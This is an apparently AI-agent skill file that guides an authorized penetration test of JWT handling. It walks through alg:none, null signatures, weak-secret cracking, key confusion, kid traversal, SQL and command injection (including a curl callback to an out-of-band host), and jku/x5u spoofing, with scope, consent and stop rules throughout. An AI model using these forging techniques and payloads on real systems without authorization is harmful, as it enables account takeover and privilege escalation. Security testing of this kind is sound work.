---
id: jwt
name: JWT
description: "JSON Web Token attacks: alg:none, null signature, weak-secret cracking, RS256→HS256 key confusion, kid injection (traversal/SQLi/CMDi), jwk embedding, jku spoofing, x5u/x5c injection, claim tampering and cross-service relay."
aliases: [jwt, json-web-token, jwt-attack]
triggers: [jwt, json web token, bearer token, alg none, key confusion, rs256 hs256, kid injection, jku spoofing, jwk injection, claim tampering]
route: api
---

# JWT

<!-- Authority: AGENTS.md > prioritization.md > this skill. Do not weaken scope, evidence or FP gates. -->
<!-- Scope is JWT only. OAuth flow abuse → api-testing / auth-bypass. Session lifecycle → auth-bypass. -->
<!-- Tool watchdog applies: any cracker / brute-force / fuzzer > 5 minutes triggers the check below. -->
<!-- OOB uses only the user-provided Collaborator/Interactsh domain. Never self-trigger. -->
<!-- Stop at first proof: forged token accepted for a real action, not just crypto weakness. -->
<!-- No destructive proofs: forged token tested on a read-only endpoint first; no real privilege change. -->

## When to use

The application issues a JWT (in `Authorization: Bearer`, a cookie, a query param,
a JSON body, or a hidden form field) and verifies it server-side.

Also use when:

- A JWKS endpoint exists (`/.well-known/jwks.json`, `/jwks.json`, `/openid/connect/jwks.json`, `/api/keys`, `/oauth2/v1/certs`).
- The JWT header contains `kid`, `jku`, `x5u`, or `x5c`.
- The token uses `HS256` (symmetric) or `RS256` (asymmetric).
- Claims include `role`, `isAdmin`, `sub`, `email`, `tier`, `permissions`.

Out of scope (load the listed skill):

- OAuth flow (`state`, `redirect_uri`, code reuse, implicit flow) → `api-testing` (Phase 6) or `auth-bypass`
- Session cookie lifecycle, fixation, refresh → `auth-bypass`
- Token leakage via Referer/logs → `cors` / `auth-bypass` (enumeration/leak phases)
- Weak-secret GPU cracking orchestration → route to `credential-recovery` (do not run hashcat here beyond a bounded dictionary check)

## Preconditions

- Scope confirmed by `runtime_preflight.py` with explicit `--scope` patterns.
- A JWT from your own account (never a real user's token).
- The endpoint that consumes the token (read-only first).
- Baseline request/response with a valid token (raw, timestamped).
- `jwt_tool` installed (or `pyjwt` + `openssl`) for local forging.
- Stop condition written: first forged token accepted for a real action, then stop.
- Tool watchdog armed (see below).

## Tool watchdog (mandatory rule)

Any command running **more than 5 minutes** triggers:

1. Is it producing output? Inspect log, stdout, `ps -o pid,etime,pcpu,pmem,cmd -p <pid>`, `lsof -p <pid>`.
2. Is it stuck? No new lines in 60s, CPU ~0%, network idle.
3. **Ask the user before killing.** Report: elapsed, last output line, suspected cause, exact kill command.
4. On approval: `SIGTERM`, wait 10s, then `SIGKILL`.
5. Record in `notes/session-bootstrap.md`: tool, start UTC, kill UTC, reason, evidence path.

Applies to `jwt_tool`, `hashcat`, `john`, custom forking scripts.

## Phase 0 — Anatomy and recon

### Locate the JWT

| Location | Field |
| --- | --- |
| Authorization header | `Authorization: Bearer eyJ...` |
| Cookies | `token=`, `session=`, `jwt=` |
| URL params | `?token=eyJ...` |
| POST body | `{"token":"eyJ..."}` |
| Hidden form fields | `<input name="token" value="eyJ...">` |

### Decode

```bash
python3 jwt_tool.py <JWT>
# or
echo -n '<header_b64>' | base64 -d 2>/dev/null
echo -n '<payload_b64>' | base64 -d 2>/dev/null
```

### Identify the algorithm

| Algorithm | Type | Applicable attacks |
| --- | --- | --- |
| HS256/384/512 | Symmetric (HMAC) | Weak-secret crack, alg:none, null sig |
| RS256/384/512 | Asymmetric (RSA) | Key confusion, header injection, alg:none |
| ES256/384/512 | Asymmetric (ECDSA) | Nonce reuse, header injection, alg:none |
| PS256/384/512 | Asymmetric (RSA-PSS) | Header injection, alg:none |

### Public key discovery (for RS/PS)

```bash
curl -s https://TARGET/.well-known/jwks.json
curl -s https://TARGET/jwks.json
curl -s https://TARGET/openid/connect/jwks.json
curl -s https://TARGET/api/keys
curl -s https://TARGET/oauth2/v1/certs

# Extract from TLS cert
openssl s_client -connect TARGET:443 2>&1 < /dev/null | sed -n '/-----BEGIN/,/-----END/p' > cert.pem
openssl x509 -pubkey -in cert.pem -noout > pubkey.pem
```

### Interesting claims

| Claim | Significance |
| --- | --- |
| `sub` | User id — impersonation target |
| `role` / `admin` | Authorization — privilege escalation |
| `exp` | Expiration — extend or remove |
| `iss` | Issuer — cross-service relay |
| `kid` | Key id — injection target |
| `jku` / `x5u` | Key URL — SSRF / spoofing target |
| `tier` / `permissions` | Plan/ACL — escalation |

## Phase 1 — alg:none (CVE-2015-9235)

The server accepts `alg: "none"` and skips signature verification.

```bash
python3 jwt_tool.py <JWT> -X a
```

Manual:

```bash
echo -n '{"alg":"none","typ":"JWT"}' | base64 -w0 | tr '+/' '-_' | tr -d '='
echo -n '{"sub":"admin","role":"admin","iat":1516239022}' | base64 -w0 | tr '+/' '-_' | tr -d '='
# Token = header.payload.   (trailing dot, empty signature)
```

Case variants (naive validation bypass):

```text
"alg":"none"
"alg":"None"
"alg":"NONE"
"alg":"nOnE"
```

- [ ] If accepted → forge the admin token with the desired claims.
- [ ] Test on a read-only endpoint first (e.g., `/me`, `/profile`).
- [ ] Confirm the response reflects the forged identity.

## Phase 2 — Null signature (CVE-2020-28042)

Keep the algorithm header but strip the signature; some implementations check the algorithm but skip signature verification.

```bash
python3 jwt_tool.py <JWT> -X n
```

Manual: take a valid JWT, modify claims, replace the signature with an empty string (keep the trailing dot).

```text
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.<modified_payload>.
```

- [ ] Same proof rule as Phase 1.

## Phase 3 — Weak-secret crack (HS256/384/512)

Bounded dictionary check only. For GPU-accelerated cracking, save the JWT hash
and route to `credential-recovery`.

```bash
# Save the token hash for the orchestrator / credential-recovery
echo -n '<JWT>' > engagement/evidence/jwt-hash.txt
# hashcat mode: 16500 (HS256), 16600 (HS384), 16700 (HS512)

# Bounded dictionary check (top-1k, ≤5 min)
python3 jwt_tool.py <JWT> -C -d /usr/share/wordlists/rockyou.txt
```

Common weak secrets to try manually:

```text
secret, password, 123456, qwerty, changeme, your-256-bit-secret,
APP_NAME, app_name, production, jwt_secret, SECRET_KEY
```

If cracked:

```bash
python3 jwt_tool.py <JWT> -T -S hs256 -p "cracked_secret"
# Interactive: modify claims, then sign
```

- [ ] Forge only on your own test token; verify on a read-only endpoint.
- [ ] Do not run hashcat at volume here; route to `credential-recovery`.

## Phase 4 — Key confusion RS256 → HS256 (CVE-2016-5431)

The server uses RS256 (public key verifies), but accepts HS256 when the token header says so — using the public key as the HMAC secret.

Requires: the RSA public key (`pubkey.pem`).

```bash
python3 jwt_tool.py <JWT> -X k -pk pubkey.pem
```

Manual (openssl + Python):

```bash
# 1. Public key hex
cat pubkey.pem | xxd -p | tr -d '\n'

# 2. Header {"alg":"HS256","typ":"JWT"} + modified payload
# 3. Sign with public key as HMAC secret
echo -n "<header_b64>.<payload_b64>" | \
  openssl dgst -sha256 -mac HMAC -macopt hexkey:$(cat pubkey.pem | xxd -p | tr -d '\n')

# 4. Convert hex → Base64URL
python3 -c "
import base64, binascii
print(base64.urlsafe_b64encode(binascii.a2b_hex('<hex>')).rstrip(b'=').decode())
"
```

Burp JWT Editor workflow:

1. Get public key from `.well-known/jwks.json`.
2. JWT Editor Keys → New RSA Key → paste JWK.
3. Copy the PEM from the key dialog; Base64-encode it.
4. JWT Editor Keys → New Symmetric Key → set `k` = Base64-encoded PEM.
5. Edit JWT: change `alg` to `HS256`, modify claims, sign with the symmetric key.

Public key recovery (if no JWKS):

```bash
docker run -it ttervoort/jws2pubkey "$(cat jwt1.txt)" "$(cat jwt2.txt)" > pubkey.jwk
```

- [ ] PEM must include `-----BEGIN PUBLIC KEY-----` headers.
- [ ] Try PKCS#1 and PKCS#8 formats.
- [ ] Some libraries reject HS256 when configured for RS256 — only vulnerable libraries are affected.

## Phase 5 — kid injection

The `kid` header selects which key verifies the token. If used in file paths or
database queries, it's injectable.

Path traversal (sign with known file content):

```bash
# /dev/null = empty content → sign with empty string
python3 jwt_tool.py <JWT> -I -hc kid -hv "../../dev/null" -S hs256 -p ""

# /proc/sys/kernel/randomize_va_space = "2" → sign with "2"
python3 jwt_tool.py <JWT> -I -hc kid -hv "/proc/sys/kernel/randomize_va_space" -S hs256 -p "2"
```

SQL injection (force a known secret):

```json
{
  "alg": "HS256",
  "typ": "JWT",
  "kid": "key1' UNION SELECT 'ATTACKER_SECRET' -- -"
}
```

```bash
python3 jwt_tool.py <JWT> -I -hc kid -hv "' UNION SELECT 'ATTACKER' -- -" -S hs256 -p "ATTACKER"
```

Command injection (if `kid` reaches a shell):

```json
{ "kid": "/path/to/key; curl http://<collab>/$(whoami)" }
```

- [ ] Only with the user-provided Collaborator; OOB consent rule applies.
- [ ] Do not trigger a real shell; proof = callback received.

## Phase 6 — jwk embedding (CVE-2018-0114)

Embed an attacker-controlled public key in the JWT header. The server uses it to
verify the token you signed with your private key.

```bash
python3 jwt_tool.py <JWT> -X i
```

Burp JWT Editor: Edit JWT → Attack → Embedded JWK.

Manual:

```json
{
  "alg": "RS256",
  "typ": "JWT",
  "jwk": {
    "kty": "RSA",
    "kid": "attacker-key",
    "use": "sig",
    "e": "AQAB",
    "n": "<attacker-public-key-modulus>"
  }
}
```

- [ ] Generate RSA keypair, sign the token with your private key, embed the public key.
- [ ] Test on a read-only endpoint.

## Phase 7 — jku spoofing

Point `jku` to an attacker-controlled JWKS endpoint. The server fetches your public
key and uses it to verify the token.

```bash
python3 jwt_tool.py <JWT> -X s -ju https://<collab>/jwks.json
```

Setup attacker JWKS:

```bash
openssl genrsa -out attacker.pem 2048
openssl rsa -in attacker.pem -pubout -out attacker_pub.pem

python3 -c "
from Crypto.PublicKey import RSA
import base64
key = RSA.import_key(open('attacker_pub.pem').read())
n = base64.urlsafe_b64encode(key.n.to_bytes((key.n.bit_length()+7)//8, 'big')).rstrip(b'=').decode()
e = base64.urlsafe_b64encode(key.e.to_bytes((key.e.bit_length()+7)//8, 'big')).rstrip(b'=').decode()
print(f'{{\"keys\":[{{\"kty\":\"RSA\",\"kid\":\"attacker\",\"use\":\"sig\",\"n\":\"{n}\",\"e\":\"{e}\"}}]}}')
" > jwks.json
```

Forged header:

```json
{
  "alg": "RS256",
  "typ": "JWT",
  "kid": "attacker",
  "jku": "https://<collab>/jwks.json"
}
```

jku URL restriction bypass (if the server validates the domain):

```text
https://TARGET/.well-known/jwks.json@<collab>/jwks.json
https://TARGET#@<collab>/jwks.json
https://<collab>/jwks.json?TARGET
https://TARGET/redirect?url=https://<collab>/jwks.json
```

- [ ] OOB uses only the user-provided Collaborator.
- [ ] JWKS must be served over HTTPS if the target validates the scheme.
- [ ] Test on a read-only endpoint.

## Phase 8 — x5u / x5c injection

`x5u` — point to an attacker-controlled X.509 certificate:

```bash
openssl req -x509 -nodes -days 365 -newkey rsa:2048 -keyout attacker.key -out attacker.crt
# Host attacker.crt, set x5u header to https://<collab>/attacker.crt
# Sign token with attacker.key
```

`x5c` — embed the certificate chain directly in the header:

```bash
cat attacker.crt | grep -v '^-----' | tr -d '\n'
# Embed in x5c array in JWT header
```

- [ ] OOB uses only the user-provided Collaborator.
- [ ] Test on a read-only endpoint.

## Phase 9 — Claim tampering

After finding a signing bypass (Phase 1–8), modify claims for privilege escalation.

### Escalation targets

```json
{"sub":"1234","role":"user"} → {"sub":"1234","role":"admin"}
{"sub":"user1"} → {"sub":"user1","admin":true}
{"sub":"lowpriv-user"} → {"sub":"admin-user-id"}
{"email":"attacker@evil.com"} → {"email":"admin@target.com"}
{"tier":"free"} → {"tier":"premium"}
{"permissions":["read"]} → {"permissions":["admin","write","delete"]}
```

### Expiration bypass

```json
{"sub":"user","exp":1516239022} → {"sub":"user"}
{"sub":"user","exp":1516239022} → {"sub":"user","exp":9999999999}
```

### Cross-service relay

- [ ] Obtain a valid JWT from Service B (same issuer).
- [ ] Replay it against Service A.
- [ ] If accepted → account takeover across services.
- [ ] Only on your own accounts.

## High-value signals

- `alg:none` accepted for a real action.
- Null signature accepted.
- Weak secret cracked and forged token accepted.
- RS256→HS256 confusion accepted.
- `kid` traversal/SQLi/CMDi reaches a known value.
- `jwk` embedded key trusted.
- `jku`/`x5u` fetch honored from an attacker origin.
- Claim tampering reaches a privileged action.
- Expired token still accepted.
- Cross-service relay accepted.

## Evidence

- Original token (redacted) + decoded header/payload.
- Forged token (redacted) + the exact manipulation (`alg`, `kid`, `jku`, claim).
- The endpoint that accepted the forged token + response (before/after).
- For weak-secret: the cracked secret + a forged token proving acceptance.
- For `jku`/`x5u`: Collaborator log excerpt (timestamp, source IP).
- One-sentence impact statement and stop point.
- Redact cookies, tokens, PII; keep raw locally.

## False positives

- `alg:none` rejected with a clean error (no privileged action reached).
- Forged token rejected by the gateway but not tested at the app (confirm at the app).
- Weak secret cracked but the server rejects the forged token (key rotation).
- `kid` traversal returns an error page (file not readable as key).
- `jku` fetch blocked by egress restrictions.
- Claim tampering accepted but the server re-derives role from the DB.
- Expired token accepted only because the test clock is skewed.
- Cross-service relay accepted but the second service is out of scope.

## Learning engine hooks (optional, recommended)

- `during_testing` signals: `jwt_alg_none_accepted`, `jwt_null_sig_accepted`,
  `jwt_weak_secret_cracked`, `jwt_rs256_hs256_confusion`,
  `jwt_kid_traversal`, `jwt_kid_sqli`, `jwt_jwk_embedded_trusted`,
  `jwt_jku_spoof_accepted`, `jwt_x5u_injection`, `jwt_claim_escalation`,
  `jwt_expired_accepted`, `jwt_cross_service_relay`.
- `after_finding` severity calibrated by `prioritization.md`; non-confirmed capped at P2.

## Promotion & FP gate

- Never promote past `OBSERVATION` without reproducing twice from a clean session.
- Apply the ten-question FP gate in `prioritization.md` §17.3 before any report.
- Stop at the first forged token accepted for a real action.
- No destructive proofs: test on a read-only endpoint first; no real privilege change.
- Weak-secret cracking is bounded (≤5 min); route GPU cracking to `credential-recovery`.
- `jku`/`x5u`/CMDi use only the user-provided Collaborator.

## Reporting

Describe the algorithm, the header field abused (`alg`, `kid`, `jku`, `x5u`,
`jwk`), the exact forged token, and the endpoint that accepted it. Include the
decoded header/payload, the manipulation, and the before/after response.
Recommend: enforce a fixed algorithm, reject `none`, pin the `kid` to a server-side
map, allowlist `jku`/`x5u` origins, validate claims server-side (do not trust
`role`/`tier`), enforce `exp`/`nbf`, and rotate weak secrets.
